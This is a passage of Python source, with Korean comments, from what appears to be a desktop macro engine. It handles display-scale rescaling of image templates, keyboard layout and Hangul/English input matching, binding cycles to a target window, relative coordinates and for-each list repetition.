        125% PC(꾸러미로 옮긴 경우)에서 그대로 비교하면 50~60%밖에 안 맞아, 사용자가 유사도를 낮추다
        엉뚱한 곳을 누르게 됐다. 배율을 모르는 옛 그림(capture_scale 없음)은 그대로 둔다."""
        self._note_look_change(item)
        try:
            captured = float(item.get("capture_scale") or 0)
        except (TypeError, ValueError):
            return template
        if captured <= 0:
            return template
        now = window_utils.scale_percent_for_regions(item.get("search_regions"))
        if not now or abs(now - captured) < 1:
            return template
        ratio = now / captured
        if not (0.4 <= ratio <= 3.0):
            return template
        import cv2
        height, width = template.shape[:2]
        size = (max(1, int(round(width * ratio))), max(1, int(round(height * ratio))))
        resized = cv2.resize(template, size, interpolation=cv2.INTER_AREA if ratio < 1 else cv2.INTER_CUBIC)
        if self.update_status:
            once = self.__dict__.setdefault("_scale_noted", set())
            key = (item.get("name") or id(item), captured, now)
            if key not in once:
                once.add(key)
                self.update_status(f"🖼 '{item.get('name') or '이미지'}'은(는) 화면 배율 {captured:g}%에서 캡처한 이미지입니다 — "
                                   f"현재 화면({now}%)에 맞춰 크기를 변경해 찾습니다")
        return resized

    @staticmethod
    def _look_hints(item):
        """그림을 잡을 때와 지금 화면 설정(다크·고대비·텍스트 크기)이 다른 점 - 실패 카드·🔍 지금 찾아보기에 쓴다."""
        then = (item or {}).get("capture_look")
        if not isinstance(then, dict):
            return []
        try:
            return window_utils.look_differences(then, window_utils.display_look())
        except Exception:
            return []

    def _note_look_change(self, item):
        """🎨 그림을 잡을 때와 다크 모드·고대비·텍스트 크기가 다르면 그림마다 한 번 알린다(4차 점검 C6) - 색·글자 크기가 달라
        못 찾는 것을 사용자는 '그림이 고장 났다'로만 봤다. 크기와 달리 색은 맞춰 줄 수 없어 알리기만 한다."""
        then = item.get("capture_look")
        if not isinstance(then, dict) or not self.update_status:
            return
        once = self.__dict__.setdefault("_look_noted", set())
        key = item.get("name") or id(item)
        if key in once:
            return
        once.add(key)
        try:
            diffs = window_utils.look_differences(then, window_utils.display_look())
        except Exception:
            return
        if diffs:
            self.update_status(f"🎨 '{item.get('name') or '이미지'}': " + ", ".join(diffs)
                               + " — 모양이 달라 찾지 못할 수 있습니다. 그 설정을 맞추거나 현재 화면에서 이미지를 다시 캡처하세요")

    def _note_layout_change(self, action):
        """녹화한 자판과 지금 맨 앞 창의 자판이 다르면 실행마다 한 번 알린다. 키 이름만 저장하므로 일본어 자판에서 녹화한
        '='는 한국어 자판에서 '-' 자리를 누른다. 글자를 넣는 일이면 붙여넣기·글자 입력 액션이 안전하다."""
        then = action.get("keyboard_layout")
        if not then or self.dry_run or not self.update_status:
            return
        noted = self.__dict__.setdefault("_layout_noted", set())
        now = window_utils.keyboard_layout()
        if not now or now == then or (then, now) in noted:
            return
        noted.add((then, now))
        names = window_utils.LAYOUT_NAMES
        self.update_status(f"⌨️ '{action.get('name') or '녹화'}'은(는) {names.get(then, then)} 자판에서 녹화했습니다"
                           f"(지금은 {names.get(now, now)}) - 기호 키가 다른 텍스트로 입력될 수 있습니다. "
                           "텍스트를 입력하는 부분은 ⌨️ 텍스트 입력(붙여넣기)으로 변경하면 자판과 상관없습니다.")

    def _switch_ime(self, hwnd, hangul):
        """맨 앞 창의 한/영을 바꾼다 → 바뀌었으면 True. 사람처럼 **한/영 키를 눌러서** 바꾼다.

        입력기에 보내는 명령(set_ime_hangul)은 새로 연 창에서 '바뀌었다'고 답하고도 영문으로 들어갔다(2026-12-26 실측:
        명령 0/3, 한/영 키 3/3). 명령은 키가 듣지 않을 때만 쓴다."""
        for _ in range(2):      # 글자 칸이 막 앞에 나오던 중이면 거꾸로 바뀔 수 있다 - 그때는 한 번 더 누르면 돌아온다
            self._guard_bound_input()
            note_injected_keys("hangul")
            self._send_input(window_utils.tap_hangul_key)
            end = time.monotonic() + self.IME_SWITCH_WAIT
            while time.monotonic() < end:
                if window_utils.ime_hangul(hwnd) == hangul:
                    return True
                time.sleep(0.01)
        return window_utils.set_ime_hangul(hwnd, hangul)

    IME_SWITCH_WAIT = 0.4       # 초. 보통 0.01초면 바뀐다

    def _match_recorded_ime(self, action):
        """녹화할 때의 한/영 상태로 맨 앞 창을 맞춘다(3차 점검 F4). 녹화한 'abc'가 한글 모드 창에서 'ㅁㅠㅊ'로
        들어가거나, 녹화한 한/영 키가 시작 상태에 따라 거꾸로 뒤집히던 것을 막는다. 상태를 모르면(옛 녹화·한국어
        자판이 아님) 아무것도 하지 않는다."""
        caps = action.get("caps_lock")
        if isinstance(caps, bool) and not self.dry_run and window_utils.caps_lock_on() == (not caps):
            # 켜 둔 채 녹화한 'BCD'가 'bcd'로, 꺼 두고 녹화한 비밀번호가 대문자로 들어가던 것(2026-12-26).
            note_injected_keys("caps lock")
            self._send_input(keyboard.press_and_release, "caps lock")
            if self.update_status:
                self.update_status("⌨ Caps Lock을 녹화할 때처럼 켰습니다" if caps else "⌨ Caps Lock을 녹화할 때처럼 껐습니다")
        wanted = action.get("ime_hangul")
        if not isinstance(wanted, bool) or self.dry_run:
            return
        hwnd = window_utils.foreground_window()
        current = window_utils.ime_hangul(hwnd)
        if current is None:
            return
        if current == wanted:
            # 맞다고 읽혀도 한 번 더 맞춘다(알리지는 않는다). 글자 칸이 아직 포커스를 받기 전이면 바깥 창의 옛 값을
            # 읽어 '이미 맞다'로 넘어갔고 'dkssud'가 영문으로 들어갔다(2026-11-08 실측 한 번 - 까닭은 추정).
            window_utils.set_ime_hangul(hwnd, wanted)
            return
        이름 = "한글" if wanted else "영문"
        if self._switch_ime(hwnd, wanted):
            if self.update_status:
                self.update_status(f"⌨ 한/영을 녹화할 때처럼 '{이름}'으로 맞췄습니다")
        else:
            self._warn_step(
                f"⌨ 한/영을 녹화할 때처럼 '{이름}'으로 맞추지 못했습니다 — 텍스트가 다르게 입력될 수 있습니다"
                f"(예: abc → ㅁㅠㅊ). 대상 창의 한/영을 직접 변경한 뒤 다시 실행하세요",
                RuntimeError(이름), once_key="ime_match_failed")

    def _bind_cycle_window(self, cycle):
        """사이클 실행 진입 시 창 바인딩을 해석해 실행 문맥(_current_bound_*)을 세운다.

        - 리허설(dry_run)에서는 창을 아예 건드리지 않는다 (해석/정렬/복원 전부 스킵).
        - 창을 못 찾으면 절대 좌표로 조용히 폴백하지 않고 즉시 정지한다 - 이 기능의 존재
          이유가 "엉뚱한 곳을 클릭하지 않는 보장"이라서, 폴백은 그 보장을 정확히 깨뜨린다.
        - 최소화된 창은 먼저 복원한다: 최소화 상태의 클라이언트 rect는 (-32000,-32000)
          근처의 쓰레기값이라 상대 좌표의 원점이 될 수 없다 (실측 확인).
        - HWND는 여기서 매번 새로 찾는다. 대상 프로그램이 재시작되면 이전 HWND는 무효라서
          실행 간에 캐시하면 안 된다 (window_utils 모듈 계약).
        - **맞는 창이 둘 이상이면 알린다.** 맨 앞 창을 골라 계속 가되 조용히는 안 간다 -
          어느 쪽이 맨 앞인지는 그때그때 달라서, 같은 매크로가 실행마다 다른 창을
          조작하게 된다. 그 사이클의 **모든 좌표**가 이 선택에 걸려 있다. 프롬프트 전송은
          같은 사정에서 아예 거절하는데(prompt_scheduler: "어느 쪽인지 모르는 채로 쏘지
          않는다"), 여기서 거절하면 두 창이 잠깐 겹치는 평범한 경우에도 매크로가 멈추므로
          알리는 쪽을 골랐다. 제목을 더 자세히 적으면 없어지는 안내다."""
        wb = cycle.get("window_binding") or {}
        if not wb.get("enabled") or self.dry_run:
            self._current_bound_hwnd = None
            self._current_bound_window_rect = None
            if wb.get("enabled") and self.dry_run:
                self._dry_run_note_window_binding(cycle, wb)
            return

        맞는창 = windows_matching_binding(wb)
        if not 맞는창 and self.is_running:
            맞는창 = self._wait_for_bound_window(wb)
            if not 맞는창 and not self.is_running:
                raise MacroTriggerException()      # 기다리는 동안 사용자가 정지했다. 실패가 아니다.
        # 같은 제목의 창이 여럿이면 이번 실행에서 ▶️ 프로그램 실행이 방금 띄운 창을 먼저 쓴다(가장 최근 것부터) - 그 창이면 묻지 않는다.
        if len(맞는창) > 1:
            for hwnd in reversed(self.__dict__.get("_launched_hwnds") or []):
                mine = [w for w in 맞는창 if int(w.get("hwnd") or 0) == hwnd]
                if mine:
                    맞는창 = mine
                    break
        말 = ambiguous_window_note(wb, 맞는창, "움직일지")
        if 말:
            self._warn_step(
                말 + " 지금은 맨 앞 창을 사용합니다 — 실행할 때마다 달라질 수 있습니다",
                LookupError(wb.get("title_pattern", "")),
                once_key="bind_ambiguous:%s:%d" % (wb.get("title_pattern", ""), len(맞는창)))
        info = 맞는창[0] if 맞는창 else None
        if not info:
            self.is_running = False
            # '바인딩'·'창 기준 좌표'는 화면이 쓰지 않는 말이고(화면은 '창 안에서'), 붙여넣기뿐인 사이클에도 좌표 이야기가
            # 나왔다. 무엇을 몇 초 찾았는지와 지금 열린 **비슷한 창**을 함께 말한다 - '주간보고서 - Excel'을 찾는데
            # '주간보고서.xlsx - Excel'이 열려 있었다(2026-11-22 처음 쓰는 사람 시험 13차 a).
            제목 = wb.get('title_pattern', '')
            # 사이클이 시작하기 **전**이라 실행 상태에 아직 이 사이클이 없다 - 실패 요약의 제목·[직접 수정]이 쓰게 채운다.
            사이클 = cycle.get("name") or ""
            사이클번호 = next((i for i, c in enumerate(self.cycles or []) if c is cycle), None)
            self.execution_status = dict(self.execution_status or {}, cycle_name=사이클, cycle_index=사이클번호)
            waited = f"{BIND_WINDOW_WAIT_SECONDS:g}초 동안 " if BIND_WINDOW_WAIT_SECONDS > 0 else ""
            try:
                # 다른 창의 제목은 실패 기록·실행 로그로 AI와 원격 알림에도 간다 - **앱 화면에서 사람이 시작한 실행만** 찾는다.
                # AI가 만든·시작한 실행이 엉뚱한 제목을 일부러 적어 화면 보기 허락 없이 다른 창(메일 등)의 제목을 알아내지 못하게(2026-11-23 점검).
                비슷한 = (window_utils.similar_window_titles(제목, wb.get("process_name") or None)
                          if getattr(self, "rehearsal_origin", "agent") == "human" else [])
            except Exception:
                비슷한 = []
            비슷한말 = (" 현재 열린 비슷한 창: " + ", ".join(f"'{t}'" for t in 비슷한) + ".") if 비슷한 else ""
            if self.update_status:
                self.update_status(
                    f"⚠️ '창 안에서' 창 '{제목}'을(를) {waited}찾지 못해 정지합니다{f'(사이클 {사이클})' if 사이클 else ''}.{비슷한말} "
                    f"창 제목이 맞는지 확인하세요 — 제목에 포함된 단어만 입력해도 됩니다(예: 파일 이름만), 다른 언어 Windows면 "
                    f"'메모장|Notepad'처럼 후보를 이어서 적을 수 있습니다.")
            # 실패로 남긴다(바로 아래 '복원 실패'와 같다). 남기지 않으면 실행 기록이 '완료'가 되어,
            # 화면에서도 AI 실행 결과에서도 아무것도 누르지 않은 실행이 성공으로 보인다(실측: 4.3 실물 확인).
            self._record_failure(
                "window_not_found",
                f"'창 안에서' 창 '{제목}'을(를) {waited}찾지 못했습니다.{비슷한말}",
                detail=("이 사이클은 지정한 창 안에서만 클릭하고 입력합니다 - 지정한 창이 열려 있어야 시작합니다. 대상 프로그램을 열거나, "
                        "사이클 🔧 속성의 '창 안에서' 창 제목을 수정하세요(제목에 포함된 단어만 입력해도 됩니다)."),
                outcome="매크로 정지", mark=[제목])
            raise MacroTriggerException()

        if window_utils.is_minimized(info["hwnd"]):
            window_utils.restore_window(info["hwnd"])
            time.sleep(0.3)  # 복원 애니메이션이 끝나야 rect가 정상값으로 돌아온다
            if window_utils.is_minimized(info["hwnd"]):
                # **복원이 안 됐으면 여기서 멈춘다.** 최소화 상태의 클라이언트 rect는
                # (-32000,-32000) 근처의 쓰레기값인데(위 주석), 그것도 엄연한 좌표라
                # 아래 `if not rect` 검사를 그냥 통과한다. 그대로 가면 이 사이클의 모든
                # 상대 좌표가 화면 밖 3만 픽셀 너머로 풀려 아무 데도 안 눌린다 - 창을
                # 못 찾았을 때 멈추는 것과 같은 사정이다(쓸 수 없는 창은 없는 창이다).
                self.is_running = False
                if self.update_status:
                    self.update_status(
                        f"⚠️ '창 안에서' 창이 최소화된 채로 복원되지 않았습니다: "
                        f"'{wb.get('title_pattern', '')}'. 대상 창을 직접 연 뒤 "
                        f"다시 실행해 주세요. 정지합니다.")
                self._record_failure(
                    "window_restore_failed",
                    f"'창 안에서' 창을 복원하지 못했습니다: '{wb.get('title_pattern', '')}'.",
                    detail="최소화 상태에서는 창 안의 좌표를 계산할 수 없습니다.",
                    outcome="매크로 정지", mark=[wb.get("title_pattern")])
                raise MacroTriggerException()

        if wb.get("align_enabled"):
            정렬됨 = window_utils.align_window(
                info["hwnd"],
                int(wb.get("align_x", 0)), int(wb.get("align_y", 0)),
                int(wb.get("align_width", 1280)), int(wb.get("align_height", 720)))
            time.sleep(0.15)  # OS가 이동/리사이즈를 끝낸 뒤에 rect를 읽어야 한다
            if not 정렬됨:
                # **정렬은 좌표가 성립하는 전제다.** 사용자가 이걸 켜는 이유가
                # "좌표를 잡았을 때와 같은 크기로 고정"이라, 창이 안 옮겨졌는데 그대로
                # 가면 창 안의 버튼 위치가 달라져 엉뚱한 곳을 누른다. 원점은 실제 창에서
                # 다시 읽으므로 통째로 어긋나지는 않지만, 크기가 다르면 안쪽 배치가 다르다.
                # 🪟 창 크기·위치 조절 액션은 같은 실패를 이미 이렇게 다룬다("성공했다고
                # 하는 것이 위험하다 - 뒤따르는 상대 좌표가 옮겨지지 않은 창을 기준으로
                # 풀린다"). 멈추지는 않는다 - 창은 있고 원점도 읽히므로, 알리고 계속 간다.
                self._log_and_notify(
                    f"‘창 안에서’의 자동 정렬이 실패했습니다: "
                    f"'{wb.get('title_pattern', '')}' — 창이 지정한 위치·크기로 "
                    f"이동하지 않았습니다. 창 안의 좌표가 어긋날 수 있습니다",
                    RuntimeError(str(wb.get("title_pattern", ""))),
                    once_key="bind_align_failed:%s" % wb.get("title_pattern", ""))
                self._record_failure(
                    "window_align_failed",
                    f"‘창 안에서’의 자동 정렬이 실패했습니다: '{wb.get('title_pattern', '')}'.",
                    detail="지정: %s,%s %sx%s" % (
                        wb.get("align_x", 0), wb.get("align_y", 0),
                        wb.get("align_width", 1280), wb.get("align_height", 720)),
                    outcome="계속 진행(창 안의 좌표가 어긋날 수 있음)", mark=[wb.get("title_pattern")])

        rect = window_utils.get_client_rect_on_screen(info["hwnd"])
        if not rect:
            self.is_running = False
            if self.update_status:
                self.update_status(f"⚠️ '창 안에서' 창의 위치를 읽을 수 없습니다: '{wb.get('title_pattern', '')}'. 정지합니다.")
            # 위 '창을 찾지 못함'과 같은 이유로 실패로 남긴다 - 상태줄만 흘리면 실행 기록·AI 실행 결과가 '완료'가 된다.
            self._record_failure(
                "window_rect_unavailable",
                f"'창 안에서' 창의 위치를 읽을 수 없습니다: '{wb.get('title_pattern', '')}'. 정지합니다.",
                detail="창이 방금 닫혔거나 위치를 확인할 수 없는 창일 수 있습니다. 대상 프로그램을 다시 연 뒤 실행하세요.",
                outcome="매크로 정지", mark=[wb.get("title_pattern")])
            raise MacroTriggerException()

        self._current_bound_hwnd = info["hwnd"]
        self._current_bound_window_rect = rect

    def _resolve_action_coords(self, action):
        """액션의 좌표를 실행용 화면 절대 좌표로. coord_space가 "relative"가 아니면 그대로
        (기존 동작과 완전히 동일), "relative"면 현재 바인딩된 창의 클라이언트 원점을 더한다.
        상대 좌표인데 바인딩된 창이 없으면(바인딩 안 켠 사이클/사이클 밖 실행) 즉시 정지 -
        원점을 모르는 상대 좌표를 그대로 화면 좌표로 쓰면 (50,80) 같은 화면 왼쪽 위를
        클릭하게 되는데, 그게 바로 이 기능이 막으려는 오클릭이다."""
        coords = self._normalized_action_coords(action)
        if action.get("coord_space") != "relative":
            return coords
        rect = self._current_bound_window_rect
        if not rect:
            self._stop_without_bound_window(
                action, f"'{action.get('name', '액션')}'은 창 기준(상대) 좌표인데 현재 '창 안에서' 창이 없습니다.")
        left, top = rect[0], rect[1]
        return [(int(c[0]) + left, int(c[1]) + top) for c in coords]

    def _resolve_action_paths(self, action):
        """녹화/다중 액션의 드래그 경로(paths)를 실행용 화면 절대 좌표로.

        **_resolve_action_coords와 반드시 짝으로 써야 한다.** 그 함수는 coords만 번역하는데,
        녹화 액션의 드래그는 경로를 paths에서 따로 읽어 pyautogui.moveTo에 그대로 넘긴다 -
        coords만 상대에서 풀고 paths를 그냥 두면 클릭은 제자리인데 드래그만 화면 왼쪽 위로
        끌려간다(좌표 두 벌이 서로 다른 기준을 갖게 되므로)."""
        raw_paths = action.get("paths")
        if raw_paths is None:
            paths = []
        elif not isinstance(raw_paths, (list, tuple)):
            self._step_failed(action, 
                f"'{action.get('name') or action.get('id') or '녹화 액션'}'의 드래그 경로가 잘못되어 실행을 건너뜁니다",
                ValueError(bad_value_note(raw_paths)),
                once_key=f"record_bad_paths:{action.get('id') or action.get('name') or 'record'}")
            return None
        else:
            paths = []
            for path in raw_paths:
                if path is None or path == []:
                    paths.append(path)
                    continue
                if not isinstance(path, (list, tuple)):
                    paths = None
                    break
                normalized_path = []
                for point in path:
                    coordinates = self._saved_coordinate_pair(point)
                    if coordinates is None:
                        paths = None
                        break
                    normalized_path.append(coordinates)
                if paths is None:
                    break
                paths.append(normalized_path)
            if paths is None:
                action_key = action.get("id") or action.get("name") or "record"
                보일이름 = action_display_name(action, "record")
                self._step_failed(action, 
                    f"'{action.get('name') or action_key}'의 드래그 경로 점이 잘못되어 실행을 건너뜁니다",
                    ValueError("invalid drag path"), once_key=f"record_bad_paths:{action_key}")
                return None
        if action.get("coord_space") != "relative":
            return paths
        rect = self._current_bound_window_rect
        if not rect:
            return paths   # coords 쪽에서 이미 정지·예외 처리된다 (_resolve_action_coords)
        left, top = rect[0], rect[1]
        out = []
        for p in paths:
            out.append([(int(pt[0]) + left, int(pt[1]) + top) for pt in p] if p else p)
        return out

    def _resolve_background_context(self, action):
        """input_mode가 "background"면 (hwnd, client_left, client_top)을, 아니면 None.

        배경 입력은 어느 창에 메시지를 보낼지가 있어야 하므로 창 바인딩(기능 #1)에 얹힌다.
        바인딩된 창이 없는데 배경 입력을 만나면 실제 커서로 조용히 대체하지 않고 **즉시
        정지**한다 - 커서가 갑자기 움직이며 엉뚱한 곳을 누르는 것보다, 명확히 멈추는 게
        훨씬 알아채기 쉬운 실패다(계획서 설계). 리허설은 애초에 여기 오지 않는다
        (_execute_single_action이 그 전에 _dry_run_simulate_action으로 빠진다).

        좌표 통일: 배경 메시지는 client 좌표가 필요하고, 호출부는 _resolve_action_coords를
        거친 **화면 좌표**를 넘긴다. 그래서 (left, top)만 돌려주면 호출부가 화면-원점으로
        빼서 client를 얻는다 - 액션이 절대든 상대든 이 한 번의 뺄셈으로 통일된다."""
        if action.get("input_mode") != "background":
            return None
        hwnd = self._current_bound_hwnd
        rect = self._current_bound_window_rect
        if not hwnd or not rect:
            self._stop_without_bound_window(
                action, f"'{action.get('name', '액션')}'은 배경 입력 모드인데 현재 '창 안에서' 창이 없습니다.")
        return (hwnd, rect[0], rect[1])

    def _stop_without_bound_window(self, action, why):
        """'창 안에서' 창이 있어야 하는 액션인데 없다 - 정지하고 실패로 남긴다. 상태줄로만 말하면 아무것도 누르지
        않은 실행이 실행 기록·AI 실행 결과에 '끝까지'로 남는다(_bind_cycle_window의 창 못 찾음과 같다)."""
        if self.update_status:
            self.update_status(f"⚠️ {why} 사이클 설정에서 ‘창 안에서’를 켜세요. 정지합니다.")
        self._record_failure("bound_window_missing", why, detail="사이클 설정에서 ‘창 안에서’를 켜세요.",
                             outcome="매크로 정지", action=action)
        self.is_running = False
        raise MacroTriggerException()

    def _execute_cycle_logic(self, c_idx):
        """창 바인딩 문맥을 세우고 본문(_execute_cycle_logic_body)을 실행하는 래퍼.

        이전 문맥을 저장했다가 finally로 복원하므로, 트리거가 다른 사이클을 실행하는 중첩
        상황에서도 _current_bound_*는 항상 "가장 안쪽에서 실행 중인 사이클"의 것이다. 덕분에
        사이클 밖(전역 시퀀스의 단독 액션 등)에서는 자연스럽게 None으로 남고, 상대 좌표
        액션이 엉뚱한 창 기준으로 번역되는 일이 구조적으로 없다. stop/restart 예외가
        빠져나갈 때도 finally는 돌지만, 그 시점엔 실행이 끝나는 중이라 무해하다."""
        if c_idx >= len(self.cycles): return
        of_item, self._stop_frame_ready = self._stop_frame_ready, False
        prev_binding = (self._current_bound_hwnd, self._current_bound_window_rect)
        prev_step = (self._current_step, self._current_step_index, self._current_step_raw_index,
                     self.execution_status, getattr(self, "_loop_progress_now", None))
        nested = self._active_cycle_depth > 0
        self._bind_cycle_window(self.cycles[c_idx])
        self._active_cycle_depth += 1
        try:
            try:
                self._execute_cycle_logic_body(c_idx, of_item)
            except CycleBreakException:
                # 몸통 안의 트리거·재시도는 스스로 잡는다. 여기까지 오는 것은 사이클의 반복 사이 대기 등
                # 몸통의 다른 자리에서 배경 트리거가 "이 사이클 중단"을 건 경우다 - 이 사이클만 끝낸다.
                pass
            if nested:
                # 트리거가 부른 사이클이 끝났다 - 하던 액션으로 되돌린다. 안 그러면 그 뒤의 실패가 안쪽 사이클의 액션으로 적힌다.
                # 예외로 나갈 때는 그대로 둔다 - 오류가 난 진짜 자리를 _macro_loop가 적는다.
                (self._current_step, self._current_step_index, self._current_step_raw_index,
                 self.execution_status, self._loop_progress_now) = prev_step
        finally:
            self._active_cycle_depth -= 1
            self._current_bound_hwnd, self._current_bound_window_rect = prev_binding

    # ── 🔁 목록마다 반복 (for each) ───────────────────────────────────
    #
    # **왜 사이클의 반복 방식으로 넣었는가.** "액션 몇 개만 감싸는 반복 블록"으로 만들면
    # 스텝 목록이 평평하지 않게 되고, 그러면 블록 편집기·순서 바꾸기·"특정 액션부터 시작"·
    # 스크립트가 전부 중첩을 알아야 한다. 사이클은 이미 "순서대로 할 일 목록"이고 반복
    # 방식(한 번/N번/N초)을 고르게 되어 있으므로, 거기에 "목록의 각 항목마다"를 하나 더
    # 얹는 것이 같은 일을 하면서 새 개념을 만들지 않는다. 일부만 반복하고 싶으면 그
    # 부분을 별도 사이클로 만들어 시퀀스에 놓으면 된다 - Ornel이 원래 조립하는 방식이다.
    #
    # **목록은 줄바꿈으로 나눈 글자다**(새 변수 종류를 만들지 않는다). QR 여러 개 담기와
    # 나누기(text_edit op=split)와 파일 목록이 전부 이미 그 모양이다.
    def _for_each_items(self, cycle):
        """이 사이클이 돌 목록. 못 읽으면 None(그때는 아예 실행하지 않는다)."""
        var_name = str(cycle.get("for_each_var") or "").strip()
        if not var_name:
            self._note_for_each_skip(cycle, "🔁 반복할 목록 변수가 지정되지 않았습니다 — 이 사이클을 건너뜁니다.")
            return None
        found, list_value = self._runtime_lookup(var_name)
        if not found and self.dry_run and var_name in (getattr(self, "_rehearsal_unfilled", None) or ()):
            # 리허설이 건너뛴 단계가 채울 목록이다 - '건너뜁니다'는 틀린 말이다(부르는 쪽이 한 바퀴를 보이며 말한다).
            return []
        if not found:
            # 조용히 0바퀴 돌면 "왜 아무 일도 안 했지"가 된다. 없는 변수와 빈 목록은
            # 사용자가 해야 할 일이 다르므로(오타 고치기 vs 그냥 없는 것) 구분해서 말한다.
            self._note_for_each_skip(
                cycle, f"🔁 '{var_name}' 변수가 없어 반복할 목록을 읽지 못했습니다 — 이 사이클을 건너뜁니다.")
            return None
        self._warn_for_each_name_clash(cycle)
        raw = self._runtime_text(list_value)
        # 빈 줄은 항목이 아니다. 파일 목록이나 나누기 결과의 끝에 흔히 붙는데, 그걸
        # 항목으로 세면 마지막 한 바퀴가 빈 값으로 돌아 엉뚱한 곳을 클릭한다.
        return [line.strip() for line in raw.splitlines() if line.strip()]

    def _note_for_each_skip(self, cycle, message):
        """반복을 건너뛴 이유를 상태줄과 실행 끝의 '확인할 것'에 남긴다(테스터 점검 M1).
        예전엔 상태줄 한 줄뿐이라 파일 읽기 경로가 틀려 0건을 처리해도 일지는 '끝까지 돎'이었다."""
        if self.update_status:
            self.update_status(message)
        self._note_run_issue("warn", "for_each_skipped",
                             f"사이클 '{cycle.get('name') or '이름 없음'}': {message.lstrip('🔁 ')}")

    def _warn_for_each_name_clash(self, cycle):
        """목록·항목·번호 변수가 겹치면 알린다. 실행 중에 서로 덮어쓰기 때문이다.

        **겹치면 조용히 엉뚱해진다.** 항목이 목록과 같은 이름이면 한 바퀴마다 항목이
        목록을 덮어써서, 이 사이클을 **두 번째로 돌 때는 목록에 마지막 항목 하나만**
        남는다(실측). 번호가 항목과 같으면 ${항목}에 늘 숫자만 담긴다.

        화면(API)에서는 저장 자체를 거절한다. 여기는 저장 파일과 AI가 쓴 매크로처럼
        그 입구를 안 지나는 길을 위한 그물이고, 고치지는 않는다 - 무엇을 하려던
        것인지는 알 수 없고, 첫 바퀴들은 어차피 제대로 돌기 때문이다."""
        목록 = str(cycle.get("for_each_var") or "").strip()
        항목 = str(cycle.get("for_each_item_var") or "").strip() or "항목"
        번호 = str(cycle.get("for_each_index_var") or "").strip()
        이름 = cycle.get("name") or "사이클"
        겹침 = None
        if 항목 == 목록:
            겹침 = (f"목록 변수와 항목 변수가 둘 다 '{목록}'입니다 - 이 사이클을 두 번째로"
                  f" 실행할 때 목록에 마지막 항목만 저장되어 있습니다")
        elif 번호 and 번호 == 항목:
            겹침 = (f"항목 변수와 번호 변수가 둘 다 '{번호}'입니다 - ${{{번호}}}에는 항상"
                  f" 숫자만 저장됩니다")
        elif 번호 and 번호 == 목록:
            겹침 = (f"목록 변수와 번호 변수가 둘 다 '{목록}'입니다 - 이 사이클을 두 번째로"
                  f" 실행할 때 목록을 잃습니다")
        if 겹침:
            self._warn_step(
                f"🔁 '{이름}'의 {겹침}. 서로 다른 이름을 사용하세요",
                ValueError(f"{목록}/{항목}/{번호}"),
                once_key=f"foreach_clash:{이름}:{목록}:{항목}:{번호}")

    def _apply_for_each_item(self, cycle, items, index):
        """이번 바퀴의 항목을 변수에 담는다."""
        item_var = str(cycle.get("for_each_item_var") or "").strip() or "항목"
        self.variables[item_var] = items[index]
        self._remember_dry_run_variable_output(item_var)
        self._mark_variable_changed(item_var)
        index_var = str(cycle.get("for_each_index_var") or "").strip()
        if index_var:
            # 1부터 센다. 화면에 "3/10 처리 중"으로 보여줄 값이라 사람이 세는 방식이어야 한다.
            self.variables[index_var] = float(index + 1)
            self._remember_dry_run_variable_output(index_var)
            self._mark_variable_changed(index_var)
        if self.update_status:
            shown = items[index]
            shown = shown_text(shown)
            self.update_status(f"🔁 {index + 1}/{len(items)}: {item_var} = \"{shown}\"")

    def _cycle_repeat_wait(self, cycle, run_count):
        """사이클이 스스로 반복할 때 바퀴 사이에 쉬는 시간(초).

        **왜 새 필드(repeat_interval_*)를 쓰는가**: 사이클 속성 창에는 원래 "반복 간 대기(초)"
        라는 자유 텍스트 칸이 있었고 그 값은 cycle["intervals"]에 저장됐지만, 엔진에서 그걸
        읽는 코드가 **한 곳도 없었다** - 즉 입력해도 아무 일도 일어나지 않는 칸이었다.
        그렇다고 기존 intervals를 그대로 읽게 만들면, 저장돼 있던 기본값 1.0 때문에
        **이미 만들어둔 매크로들이 갑자기 바퀴마다 1초씩 쉬게 된다.** 그래서 새 필드를 쓰고
        기본은 0(대기 없음)으로 둔다 - 기존 매크로의 동작은 그대로다.

        필드 모양은 액션 스텝의 대기 설정과 똑같이 맞춰서 _calculate_action_wait_time을
        그대로 재사용한다(고정/랜덤/수열 + ms·초·분·시간 단위)."""
        mode = cycle.get("repeat_interval_mode", "fixed")
        pseudo = {
            "interval_mode": mode,
            "interval": cycle.get("repeat_interval", 0.0),
            "interval_unit": cycle.get("repeat_interval_unit", "s"),
            "interval_min": cycle.get("repeat_interval_min", 0.0),
            "interval_min_unit": cycle.get("repeat_interval_min_unit", "s"),
            "interval_max": cycle.get("repeat_interval_max", 0.0),
            "interval_max_unit": cycle.get("repeat_interval_max_unit", "s"),
            "sequence_type": cycle.get("repeat_sequence_type", "arithmetic"),
            "seq_start": cycle.get("repeat_seq_start", 0.0),
            "seq_step": cycle.get("repeat_seq_step", 0.0),
            "seq_custom": cycle.get("repeat_seq_custom", ""),
        }
        try:
            return max(0.0, float(self._calculate_action_wait_time(pseudo, run_count - 1)))
        except Exception:
            return 0.0

    def test_run_action(self, action_id, cycle_index=None):
        """액션 하나만 즉시 1회 실행한다. "이 좌표가 맞나?"를 확인하려고 매크로 전체를 돌리거나
        단계별 실행으로 들어갈 필요를 없애는 용도다.

        실행 루프들이 `while self.is_running`을 보기 때문에 잠깐 is_running을 켜야 하는데,
        그러면 끄는 순간 is_running 세터가 "중단 지점"을 잡아버린다(재개 기능이 오염된다).
        _current_seq_item_index를 None으로 두면 _capture_stop_point가 조기 반환하므로 그걸로 막는다.

        상대 좌표(창 기준) 액션은 사이클의 창 바인딩 문맥이 있어야 제 위치를 찾으므로,
        cycle_index를 주면 그 사이클 기준으로 바인딩한 뒤 실행한다."""
        if self.is_running:
            return {"status": "error", "message": "매크로가 실행 중입니다. 정지 후 테스트하세요."}
        if getattr(self, "is_recording", False):
            return {"status": "error", "message": "녹화 중에는 테스트할 수 없습니다."}
        if str(getattr(self, "state", "IDLE")).startswith("WAITING_"):
            return {"status": "error", "message": "좌표·키 입력 캡처 중에는 테스트할 수 없습니다."}
        action = self.actions.get(action_id)
        if not action:
            return {"status": "error", "message": "액션을 찾을 수 없습니다."}

        # 이 액션만 딱 한 번. 원본은 건드리지 않고 사본의 반복/대기만 1회로 눌러둔다.
        test_act = dict(action)
        test_act["loop_mode"] = "once"
        test_act["loop_count"] = 1
        test_act["loops"] = 1
        test_act["interval"] = 0.0
        test_act["interval_mode"] = "fixed"

        prev_binding = (self._current_bound_hwnd, self._current_bound_window_rect)
        self._current_seq_item_index = None      # 중단 지점 오염 방지 (위 docstring 참고)
        self._current_state_is_temp = False
        self.dry_run = False
        self.step_mode = False
        name = action.get("name", "액션")
        test_done = threading.Event()
        try:
